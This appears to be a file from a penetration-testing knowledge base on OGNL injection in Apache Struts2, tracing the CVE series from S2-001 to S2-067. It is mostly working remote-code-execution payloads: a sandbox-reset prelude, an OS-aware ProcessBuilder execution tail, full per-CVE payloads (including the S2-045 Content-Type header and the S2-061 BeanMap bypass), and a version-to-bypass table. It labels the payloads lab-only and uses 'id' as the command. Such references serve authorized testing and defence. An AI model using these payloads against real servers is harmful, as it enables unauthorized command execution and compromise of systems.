# OGNL & the Apache Struts2 CVE arc

OGNL is the engine behind nearly every headline Struts2 RCE. This file covers the OGNL
object model, the member-access sandbox, and the chronological CVE arc with working
payload *shapes* and the version-dependent sandbox note for each. Legend: `‹…›`
placeholder · `▸` technique · `⚑` gotcha · `★` high-signal. **RCE payloads are
lab-only; use `id`/`whoami` and your own OOB host.**

---

## OGNL object model & special variables

OGNL navigates an object graph rooted on the Struts **ValueStack**. Key symbols:

- **`#`** — references a named context variable (`#request`, `#session`, `#application`,
  `#context`, `#parameters`, `#attr`). `#foo=...` assigns.
- **`@pkg.Class@member`** — static field / static method reference
  (`@java.lang.Runtime@getRuntime()`, `@java.lang.System@getProperty('user.dir')`).
- **`%{ … }`** — in a tag attribute / string-type context, forces OGNL evaluation of the
  contents (the root of most double-evaluation bugs). `${ … }` is the legacy equivalent.
- **`new pkg.Class(args)`** — constructor invocation (`new java.lang.ProcessBuilder(...)`).
- **`#_memberAccess`** — the `MemberAccess` object that gates reflection/static/method
  calls. The entire modern exploit game is **replacing or neutering this object**.
- **`(expr1)(expr2)`** — grouping; chained `.(…)` sequences let you run many statements
  in one expression (used heavily in the Content-Type payload).

**The sandbox has three knobs (post-2.3.20):**
1. `#_memberAccess.allowStaticMethodAccess` (boolean) — older toggle.
2. `SecurityMemberAccess.excludedClasses` — e.g. `java.lang.Runtime`,
   `java.lang.ProcessBuilder`, `java.lang.System`.
3. `SecurityMemberAccess.excludedPackageNames` — e.g. `java.lang.`, `ognl.`,
   `javax`, `freemarker.`.

A modern RCE therefore has to (a) swap `#_memberAccess` for
`@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS` **and/or** (b) reach `OgnlUtil` and *clear* the
excluded lists before calling `Runtime`/`ProcessBuilder`. Which combination works depends
on the Struts version — see `06-waf-and-sandbox-bypass.md` for the version matrix.

---

## The canonical member-access reset (building block)

Every modern Struts OGNL RCE contains some flavour of this prelude:

```
(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)
```

…or, when that is itself blocked (2.3.20.3 / 2.3.24.1+), reach `OgnlUtil` via the
container and empty the blacklists:

```
(#container=#context['com.opensymphony.xwork2.ActionContext.container'])
.(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))
.(#ognlUtil.getExcludedPackageNames().clear())
.(#ognlUtil.getExcludedClasses().clear())
.(#context.setMemberAccess(#dm))
```

Then the execution tail (OS-aware):

```
.(#cmd='id')
.(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))
.(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd}))
.(#p=new java.lang.ProcessBuilder(#cmds))
.(#p.redirectErrorStream(true)).(#process=#p.start())
.(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()))
.(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())
```

⚑ The `IOUtils@copy` tail streams command output straight into the HTTP response — how
you *read* the result of a blind header/URL injection.

---

## The Struts2 CVE arc (chronological, with payload shapes)

### ▸ S2-001 (CVE-2007-4556) — altSyntax double evaluation ★
Form field values were OGNL-evaluated on validation error and re-displayed, triggering a
*second* evaluation of `%{...}`. Submit into e.g. the `password`/`username` field:
```
%{#context['xwork.MethodAccessor.denyMethodExecution']=false,
#m=#_memberAccess.getClass().getDeclaredField('allowStaticMethodAccess'),
#m.setAccessible(true),#m.set(#_memberAccess,true),
#q=@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec('id').getInputStream()),#q}
```
*Sandbox note:* pre-sandbox era — just flip `allowStaticMethodAccess` and call `Runtime`.

### ▸ S2-003 / S2-005 (CVE-2010-1870) — ParametersInterceptor OGNL
`#`/`#` smuggled into parameter names reaches the OGNL context; set
`allowStaticMethodAccess=true` then exec. Fixed by whitelisting param-name chars.

### ▸ S2-009 (CVE-2011-3923) — parameter-name OGNL re-injection
A value referenced by a top-level param name (`(top)(x)`) is re-evaluated as OGNL,
bypassing the S2-003/005 char whitelist. Same `allowStaticMethodAccess` prelude.

### ▸ S2-013 / S2-014 (CVE-2013-1966) — `includeParams` / tag URL OGNL
`<s:a>`/`<s:url>` with `includeParams="all"` evaluated request params as OGNL. Payload in
a query param:
```
${(#_memberAccess["allowStaticMethodAccess"]=true).(#cmd='id')
.(#ret=@java.lang.Runtime@getRuntime().exec(#cmd))...}
```

### ▸ S2-016 / S2-017 (CVE-2013-2251) — `action:`/`redirect:`/`redirectAction:` prefixes ★
DefaultActionMapper evaluated the value after these prefixes as OGNL. URL-encoded in the
query string:
```
?redirect:${(#a=@java.lang.Runtime@getRuntime().exec('id')).(#b=#a.getInputStream())
.(#c=new java.io.InputStreamReader(#b)).(#d=new java.io.BufferedReader(#c))
.(#e=new char[50000]).(#d.read(#e)).(#out=@org.apache.struts2.ServletActionContext@getResponse().getWriter())
.(#out.println(new java.lang.String(#e))).(#out.close())}
```
*Sandbox note:* use the `allowStaticMethodAccess` field-flip prelude for 2.3.15.x.

### ▸ S2-032 (CVE-2016-3081) — DMI method invocation (`method:`)
When Dynamic Method Invocation is enabled, `method:` prefix on a param evaluates OGNL.
Prelude clears member access via `#_memberAccess`, then `ProcessBuilder`.

### ▸ CVE-2017-5638 — S2-045 / S2-046 Content-Type OGNL ★★ (the famous one)
The Jakarta Multipart parser builds an error message from a malformed `Content-Type`
(S2-045) or `Content-Disposition`/`filename` (S2-046) header and **evaluates OGNL in it**.
Put the whole payload in the `Content-Type` **request header**:
```
Content-Type: %{(#nike='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)
.(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container'])
.(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))
.(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear())
.(#context.setMemberAccess(#dm)))).(#cmd='id')
.(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))
.(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd}))
.(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start())
.(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()))
.(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}
```
*Affected:* 2.3.5–2.3.31, 2.5–2.5.10. Output streams back in the HTTP response.
[Apache S2-045](https://cwiki.apache.org/confluence/display/WW/S2-045).

### ▸ S2-048 (CVE-2017-9791) — Struts1 plugin ActionMessage OGNL
The Struts2 Struts1-plugin showcase passed raw input into an `ActionMessage` which the tag
then OGNL-evaluated. Same member-access-reset + `ProcessBuilder` tail, delivered via the
Gangster showcase `name` field.

### ▸ S2-052 (CVE-2017-9805) — REST plugin XStream deserialization (NOT OGNL) ⚑
The REST plugin deserialized XML/JSON with XStream, yielding RCE via a Java gadget — this
is **deserialization**, not OGNL. Payload is an XStream gadget chain (`ProcessBuilder` via
`sorted-set`/`ImageIO`). See `../deserialization/03-java.md`. Listed here only to complete
the arc and to avoid misclassifying a REST-endpoint Struts RCE as OGNL.

### ▸ CVE-2018-11776 — S2-057 namespace OGNL ★★
When `alwaysSelectFullNamespace=true` and a result has no namespace, Struts evaluates the
**URL namespace** as OGNL. Delivered in the **URL path**, URL-encoded:
```
/‹app›/${(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)
.(#context=#attr['struts.valueStack'].context)
.(#container=#context['com.opensymphony.xwork2.ActionContext.container'])
.(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))
.(#ognlUtil.setExcludedClasses('')).(#ognlUtil.setExcludedPackageNames(''))
.(#q=@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec('id').getInputStream())).(#q)}/‹action›.action
```
A simple eval-proof probe (no RCE) for safe confirmation:
`/‹app›/${(111*111)}/index.action` → Location/response reflects `12321`.
*Affected:* 2.0.4–2.3.34, 2.5.0–2.5.16. [Apache S2-057](https://struts.apache.org/docs/s2-057.html),
[GitHub Security Lab analysis](https://securitylab.github.com/research/ognl-apache-struts-exploit-CVE-2018-11776/).

### ▸ S2-059 (CVE-2019-0230) — forced double OGNL evaluation
A tag attribute whose value is already user-controlled gets OGNL-evaluated a second time.
Requires an injectable `%{...}` reaching a re-evaluated attribute. Prelude = BeanMap
member-access bypass (below).

### ▸ CVE-2020-17530 — S2-061 ★ / CVE-2021-31805 — S2-062
Incomplete S2-059 fix: forced double evaluation again, when a developer uses `%{...}` on an
attribute that contains raw input. The modern **BeanMap** member-access bypass (works
around the tightened sandbox by reflecting into `memberAccess` via `commons.collections`
`BeanMap`):
```
%{(#instancemanager=#application["org.apache.tomcat.InstanceManager"])
.(#stack=#attr["com.opensymphony.xwork2.util.ValueStack.ValueStack"])
.(#bean=#instancemanager.newInstance("org.apache.commons.collections.BeanMap"))
.(#bean.setBean(#stack)).(#context=#bean.get("context")).(#bean.setBean(#context))
.(#macc=#bean.get("memberAccess")).(#bean.setBean(#macc))
.(#emptyset=#instancemanager.newInstance("java.util.HashSet"))
.(#bean.put("excludedClasses",#emptyset)).(#bean.put("excludedPackageNames",#emptyset))
.(#arglist=#instancemanager.newInstance("java.util.ArrayList")).(#arglist.add("id"))
.(#execute=#instancemanager.newInstance("freemarker.template.utility.Execute"))
.(#execute.exec({#arglist.toString().substring(1,#arglist.toString().length()-1)}))}
```
⚑ Note this instantiates `freemarker.template.utility.Execute` to run the command — a
clean example of the OGNL↔template gadget overlap. *Affected:* S2-061 ≤2.5.25; S2-062
≤2.5.29.

### ▸ CVE-2023-50164 — S2-066 / CVE-2024-53677 — S2-067 file-upload path traversal ⚑
These are **not OGNL-eval bugs** — they are *parameter-pollution* flaws in the file-upload
interceptor. A case-variant duplicate of the upload field (`uploadFileName` vs
`UploadFileName`) overrides the sanitized filename with one containing `../`, letting you
write an uploaded **JSP webshell** into the web root → request it for RCE. Listed here
because they close the Struts RCE arc and are routinely conflated with OGNL. Mechanics and
a safe PoC path in `07-exploitation-and-impact.md` and `../file-upload`.
*Affected:* S2-066 2.5.0–2.5.32 & 6.0.0–6.3.0; S2-067 up to 6.4.0 (incomplete-patch of
S2-066). [NVD CVE-2024-53677](https://nvd.nist.gov/vuln/detail/CVE-2024-53677).

---

## Version → bypass quick map

| Struts range | Working member-access approach |
|--------------|--------------------------------|
| < 2.3.15 | flip `allowStaticMethodAccess` field via reflection; call `Runtime` directly |
| 2.3.15 – 2.3.20 | set `#_memberAccess["allowStaticMethodAccess"]=true` |
| 2.3.20 – 2.3.24 / 2.5.2 | `#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS` |
| 2.3.24.1 – 2.3.31 / 2.5.2–2.5.10 | DEFAULT_MEMBER_ACCESS **and** clear `OgnlUtil` excluded lists (S2-045 shape) |
| 2.5.12 – 2.5.29 | BeanMap reflective bypass + empty `excludedClasses`/`excludedPackageNames` (S2-061 shape) |

> Full sandbox escape detail and WAF evasion: `06-waf-and-sandbox-bypass.md`. Copy-paste
> per-CVE payloads: `08-payloads-and-cheatsheet.md`.
